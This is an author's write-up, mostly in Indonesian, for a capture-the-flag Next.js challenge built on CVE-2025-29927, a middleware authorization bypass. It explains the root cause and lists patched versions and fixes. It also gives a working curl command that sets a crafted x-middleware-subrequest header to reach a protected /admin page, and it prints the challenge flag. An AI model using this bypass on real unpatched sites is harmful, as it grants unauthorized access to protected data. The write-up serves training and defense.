# Author Writeup — Healthy Bon (Next.js)

**Flag:** `ITFest26{g4nt3ng_b4ng36_y4n3_s0lv3_chl_gu3_s3l4m4ty4444}`
**Vuln:** CVE-2025-29927 — Next.js Middleware Authorization Bypass
**Affected:** Next.js `11.1.4`–`15.2.2` (patched `15.2.3`, `14.2.25`, `13.5.9`, `12.3.5`). Challenge pins **`15.2.0`**.
**CWE:** CWE-285 (Improper Authorization).

---

## 1. Permukaan

- `/admin` (`src/app/admin/page.tsx`) me-render flag dari `process.env.FLAG` (server-side, `force-dynamic`).
- `src/middleware.ts` memblokir `/admin` bila cookie `auth` != `ADMIN_TOKEN` → redirect `/` (HTTP 307).
- Tidak ada form login; `ADMIN_TOKEN` adalah rahasia server (dari `credentials.txt`). Jadi jalur normal buntu.

## 2. Akar masalah

Next.js memakai header internal **`x-middleware-subrequest`** untuk mencegah loop
saat middleware memicu subrequest. Pada versi rentan, bila header ini berisi nama
modul middleware diulang `MAX_RECURSION_DEPTH` (= **5**) kali, Next.js menganggap
request sudah melewati middleware dan **melewatinya** — sehingga proteksi auth
di middleware tidak dijalankan sama sekali.

Nama middleware diambil dari `.next/server/middleware-manifest.json`:

```json
{ "/": { "name": "src/middleware", ... } }
```

Karena file ada di `src/middleware.ts`, namanya **`src/middleware`**.

## 3. Exploit

```bash
curl -s http://TARGET:3000/admin \
  -H 'x-middleware-subrequest: src/middleware:src/middleware:src/middleware:src/middleware:src/middleware'
```

- Tanpa header → `HTTP 307` redirect ke `/` (diblok).
- Dengan header (nama diulang **5×**) → middleware dilewati → `/admin` ter-render → **flag muncul di body**.

Atau: `solver/solve.sh http://TARGET:3000`.

> Kenapa 5×? Cek-nya menghitung kemunculan nama middleware di header; ambang
> bypass = `MAX_RECURSION_DEPTH = 5`. `src/middleware` tunggal atau `middleware`
> ×5 → tetap `307` (gagal). Harus `src/middleware` **tepat sesuai manifest**, 5×.

## 4. Kenapa flag tidak bisa di-decode dari client (tujuan desain)

- `FLAG` hanya ada di **env server**, di-inject saat runtime (`compose.yaml` / `-e FLAG=`).
- Terverifikasi: string flag asli **tidak ada** di `.next/static` maupun file build mana pun.
- Jadi tidak ada shortcut "baca bundle lalu decode" seperti pada versi client-side. Satu-satunya jalan = eksploitasi bug server-side ini. **Tanpa bot.**

## 5. Perbaikan (fix)

- **Upgrade** Next.js ke `>= 15.2.3` (atau `14.2.25` / `13.5.9` / `12.3.5`). Setelah patch, header `x-middleware-subrequest` tidak lagi bisa melewati middleware.
- Jangan hanya bergantung pada middleware untuk otorisasi data sensitif; terapkan cek auth juga di level route/handler (defense-in-depth).
- Di edge/proxy, strip header `x-middleware-subrequest` dari request masuk.

## 6. Struktur

```
Dockerfile, compose.yaml, docker-entrypoint.sh  → deploy (standalone, node server.js)
.env (gitignored)                               → FLAG + ADMIN_TOKEN (rahasia server)
src/middleware.ts                               → gate /admin (yang di-bypass)
src/app/admin/page.tsx                          → render FLAG dari env
solver/solve.sh                                 → PoC exploit
```
